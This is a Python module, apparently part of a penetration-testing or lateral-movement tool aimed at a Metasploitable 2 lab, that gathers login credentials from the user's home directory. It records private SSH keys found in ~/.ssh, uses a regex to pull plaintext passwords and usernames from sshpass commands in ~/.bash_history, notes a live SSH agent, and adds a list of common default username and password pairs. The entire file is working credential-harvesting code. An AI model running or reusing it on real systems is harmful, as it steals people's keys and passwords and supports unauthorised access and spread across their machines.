# harvest.py — pull candidate creds from local home
import os
import re
from pathlib import Path

HOME = Path(os.path.expanduser("~"))
_creds: list[dict] = []


def _add(user: str, passwd: str | None = None, key: str | None = None):
    entry = {"user": user, "pass": passwd or "", "key": key or ""}
    if entry not in _creds:
        _creds.append(entry)


def scan_ssh_dir():
    ssh = HOME / ".ssh"
    if not ssh.is_dir():
        return
    for f in ssh.iterdir():
        if not f.is_file():
            continue
        if f.name in ("known_hosts", "config"):
            continue
        if f.name.endswith(".pub"):
            continue
        try:
            head = f.read_text(errors="ignore")[:64]
        except Exception:
            continue
        if "PRIVATE KEY" in head:
            _add("ubuntu", key=str(f))


def scan_bash_history():
    h = HOME / ".bash_history"
    if not h.is_file():
        return
    try:
        lines = h.read_text(errors="ignore").splitlines()
    except Exception:
        return

    for line in lines:
        # sshpass -p 'pass' ssh user@host ...
        m = re.search(
            r"sshpass\s+-p\s+['\"]?([^'\"\s]+)['\"]?\s+"
            r"(?:-\S+\s+\S*\s*)*"
            r"\S*\bssh\s+([\w.-]+)@",
            line,
        )
        if m:
            _add(m.group(2), passwd=m.group(1))


def run() -> list[dict]:
    global _creds
    _creds = []

    scan_ssh_dir()
    scan_bash_history()

    if os.environ.get("SSH_AUTH_SOCK"):
        _add("ubuntu", key="agent")

    # lab defaults — ordered by likelihood on MSF2
    _add("msfadmin", passwd="msfadmin")
    _add("ubuntu",    passwd="ubuntu")
    _add("vagrant",   passwd="vagrant")
    _add("pi",        passwd="raspberry")
    _add("root",      passwd="toor")
    _add("root",      passwd="root")
    _add("root",      passwd="password")
    _add("kali",      passwd="kali")
    _add("user",      passwd="user")

    print(f"[harvest] creds={len(_creds)}")
    for c in _creds:
        pv = "***" if c["pass"] else "''"
        print(f"  user={c['user']:<10} pass={pv:<8} key={c['key']}")
    return _creds


def creds() -> list[dict]:
    return _creds